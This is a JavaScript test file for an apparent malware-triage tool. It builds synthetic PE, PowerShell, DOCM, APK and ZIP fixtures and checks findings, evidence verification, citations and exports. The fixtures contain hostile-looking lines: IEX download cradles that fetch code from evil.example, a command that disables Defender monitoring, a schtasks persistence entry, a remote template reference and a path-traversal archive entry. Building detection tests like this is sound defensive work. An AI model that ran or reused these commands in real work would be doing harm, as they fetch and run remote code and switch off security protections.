// tests/re_3b_golden.test.js
// Golden RE eval cases (Wave 3B): synthetic, non-executable fixtures across the
// deterministic format pack. Asserts citation coverage, evidence verifier
// roundtrips, disclosure, and export integrity without live malware or network.
const { test } = require('node:test');
const assert = require('node:assert');
const fs = require('fs');
const os = require('os');
const path = require('path');

const dataDir = fs.mkdtempSync(path.join(os.tmpdir(), 'quarscope-re-golden-'));
process.env.QUARSCOPE_DATA_DIR = dataDir;
const re = require('../src/re_triage');
const reCases = require('../src/re_cases');
const verify = require('../src/re_triage_verify');
const { build: buildPe } = require('../scripts/make-re-demo');

function crc32(buf) {
  let c = 0xffffffff;
  for (let i = 0; i < buf.length; i++) {
    c ^= buf[i];
    for (let k = 0; k < 8; k++) c = (c >>> 1) ^ (0xedb88320 & -(c & 1));
  }
  return (c ^ 0xffffffff) >>> 0;
}
function makeZip(entries) {
  const locals = [];
  const centrals = [];
  let offset = 0;
  for (const e of entries) {
    const name = Buffer.from(e.name, 'utf8');
    const data = Buffer.isBuffer(e.data) ? e.data : Buffer.from(String(e.data || ''), 'utf8');
    const crc = crc32(data);
    const local = Buffer.alloc(30 + name.length);
    local.writeUInt32LE(0x04034b50, 0); local.writeUInt16LE(20, 4);
    local.writeUInt32LE(crc, 14); local.writeUInt32LE(data.length, 18); local.writeUInt32LE(data.length, 22);
    local.writeUInt16LE(name.length, 26); name.copy(local, 30);
    locals.push(local, data);
    const central = Buffer.alloc(46 + name.length);
    central.writeUInt32LE(0x02014b50, 0); central.writeUInt16LE(20, 4); central.writeUInt16LE(20, 6);
    central.writeUInt32LE(crc, 16); central.writeUInt32LE(data.length, 20); central.writeUInt32LE(data.length, 24);
    central.writeUInt16LE(name.length, 28); central.writeUInt32LE(offset, 42); name.copy(central, 46);
    centrals.push(central);
    offset += local.length + data.length;
  }
  const cd = Buffer.concat(centrals);
  const eocd = Buffer.alloc(22);
  eocd.writeUInt32LE(0x06054b50, 0); eocd.writeUInt16LE(entries.length, 8); eocd.writeUInt16LE(entries.length, 10);
  eocd.writeUInt32LE(cd.length, 12); eocd.writeUInt32LE(offset, 16);
  return Buffer.concat([...locals, cd, eocd]);
}

function fixtures() {
  const dir = fs.mkdtempSync(path.join(dataDir, 'golden-'));
  const write = (name, data) => { const p = path.join(dir, name); fs.writeFileSync(p, data); return p; };
  const ps = [
    '$b = [Convert]::FromBase64String("SQBFAFgA")',
    'IEX $b',
    'Invoke-WebRequest http://evil.example/stage2.ps1 -OutFile a.ps1',
    '$c2 = "http://198.51.100.23/gate"; $d = "c2.bad-domain.com"',
    'schtasks /create /tn Updater /tr a.ps1',
    'Set-MpPreference -DisableRealtimeMonitoring $true',
  ].join('\n');
  const docm = makeZip([
    { name: '[Content_Types].xml', data: '<Types/>' },
    { name: 'word/document.xml', data: '<w:document/>' },
    { name: 'word/vbaProject.bin', data: 'vba' },
    { name: 'word/_rels/settings.xml.rels', data: '<Relationships><Relationship Type="t" Target="http://evil.example/t.dotm" TargetMode="External"/></Relationships>' },
    { name: 'word/embeddings/oleObject1.bin', data: 'ole' },
  ]);
  const manifest = Buffer.from('\u0006\u0000com.example.golden\u0000android.permission.SEND_SMS\u0000android.permission.INTERNET\u0000', 'utf16le');
  const dex = Buffer.alloc(112);
  dex.write('dex\n', 0, 'latin1'); dex.write('035', 4, 'latin1'); dex.writeUInt32LE(112, 32); dex.writeUInt32LE(112, 36);
  dex.writeUInt32LE(500, 56); dex.writeUInt32LE(120, 64); dex.writeUInt32LE(1800, 88); dex.writeUInt32LE(40, 96);
  const apk = makeZip([
    { name: 'AndroidManifest.xml', data: manifest },
    { name: 'classes.dex', data: dex },
    { name: 'resources.arsc', data: 'res' },
  ]);
  const zip = makeZip([
    { name: 'readme.txt', data: 'Run the helper script.' },
    { name: 'scripts/dropper.ps1', data: 'IEX (New-Object Net.WebClient).DownloadString("http://evil.example/drop.ps1")' },
    { name: '../drop.exe', data: 'MZ placeholder' },
  ]);
  return [
    { name: 'demo-pe.exe', buf: buildPe(), expectFormat: 'PE', expectFindings: ['PE-RWX'] },
    { name: 'lure.ps1', buf: Buffer.from(ps), expectFormat: 'PowerShell', expectFindings: ['SCRIPT-ENCODED', 'SCRIPT-DOWNLOAD'] },
    { name: 'invoice.docm', buf: docm, expectFormat: 'OOXML', expectFindings: ['OOXML-MACRO', 'OOXML-EXTERNAL'] },
    { name: 'lure.apk', buf: apk, expectFormat: 'APK', expectFindings: ['APK-RISKY-PERMISSIONS'] },
    { name: 'bundle.zip', buf: zip, expectFormat: 'ZIP', expectFindings: ['ARCHIVE-EXECUTABLE'] },
  ].map((f) => Object.assign(f, { path: write(f.name, f.buf) }));
}

test('golden RE eval: multi-format case roundtrip with citations, verifier and exports', () => {
  const list = fixtures();
  const created = reCases.createCase({ name: 'Golden RE eval case' });
  assert.equal(created.ok, true);
  const id = created.case.id;
  const dir = path.join(reCases.casesRoot(), id);
  try {
    for (const f of list) assert.equal(reCases.addArtifact(id, f.path).ok, true, f.name);
    const triaged = reCases.triageCase(id);
    assert.equal(triaged.ok, true, JSON.stringify(triaged));
    const built = reCases.buildReport(id);
    assert.equal(built.ok, true, JSON.stringify(built));
    const r = built.report;
    assert.equal(r.artifacts.length, list.length);

    // Each artifact produced the expected format and findings, and its evidence verifies.
    const manifest = JSON.parse(fs.readFileSync(path.join(dir, 'case.json'), 'utf8'));
    for (const f of list) {
      const row = r.artifacts.find((a) => a.name === f.name);
      assert.ok(row, 'missing row for ' + f.name);
      assert.equal(row.status, 'triaged', f.name + ': ' + row.error);
      assert.equal(row.format, f.expectFormat, f.name);
      const ids = row.findings.map((x) => x.id);
      for (const want of f.expectFindings) assert.ok(ids.includes(want), f.name + ' missing ' + want + ' in ' + ids.join(','));
      const stored = manifest.artifacts.find((a) => a.id === row.id);
      const evPath = path.join(dir, row.triage.evidence);
      const checked = verify.verifyEvidence(evPath, { report: path.join(dir, row.triage.report), input: path.join(dir, stored.stored) });
      assert.equal(checked.ok, true, f.name + ': ' + JSON.stringify(checked.checks.filter((c) => !c.ok)));
    }

    // Citation coverage + ledger ids for every finding and mapped ATT&CK technique.
    const labels = new Set(r.citations.map((c) => c.label));
    const ledgerIds = new Set(r.ledger.map((l) => l.id));
    assert.equal(ledgerIds.size, r.ledger.length, 'ledger ids must be unique');
    for (const f of r.findings) {
      assert.ok(labels.has(f.citation), 'uncited finding ' + f.id);
      assert.ok(f.evidenceId && ledgerIds.has(f.evidenceId), 'finding missing ledger id ' + f.id);
    }
    for (const t of r.attack) {
      for (const e of t.evidence) {
        assert.ok(e.citation && labels.has(e.citation), 'ATT&CK evidence uncited for ' + t.techniqueId);
        if (e.evidenceId) assert.ok(ledgerIds.has(e.evidenceId));
      }
    }
    assert.ok(r.attack.length >= 5, 'expected mapped techniques across formats');
    assert.equal(r.disclosure.network, 'none');
    assert.equal(r.disclosure.externalTools.length, 0);

    // Case verifier includes citation check.
    const v = reCases.verifyCase(id);
    assert.equal(v.ok, true, JSON.stringify(v.checks.filter((c) => !c.ok)));
    assert.ok(v.checks.some((c) => c.name === 'citations' && c.ok));

    // Exports all parse/contain required content and leak no host path.
    const leaks = [dataDir, dir];
    for (const fmt of ['md', 'json', 'pdf', 'stix', 'attack', 'iocs', 'iocs-csv', 'yara', 'sigma', 'html']) {
      const ex = reCases.exportCase(id, fmt);
      assert.equal(ex.ok, true, fmt + ': ' + ex.error);
      const text = Buffer.isBuffer(ex.body) ? ex.body.toString('latin1') : String(ex.body);
      for (const leak of leaks) assert.equal(text.includes(leak), false, fmt + ' leaked host path');
      if (fmt === 'stix') {
        const stix = JSON.parse(text);
        assert.equal(stix.type, 'bundle');
        assert.ok(stix.objects.filter((o) => o.type === 'indicator').length >= list.length);
      }
      if (fmt === 'iocs') {
        const feed = JSON.parse(text);
        const types = new Set(feed.items.map((it) => it.type));
        for (const t of ['sha256', 'url', 'domain']) assert.ok(types.has(t), 'IOC feed missing ' + t);
      }
      if (fmt === 'yara') {
        assert.match(text, /DRAFT/);
        assert.equal((text.match(/^rule /gm) || []).length, list.length);
      }
      if (fmt === 'sigma') {
        assert.match(text, /status: experimental/);
        assert.ok(text.includes('http://evil.example'));
      }
    }
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
});
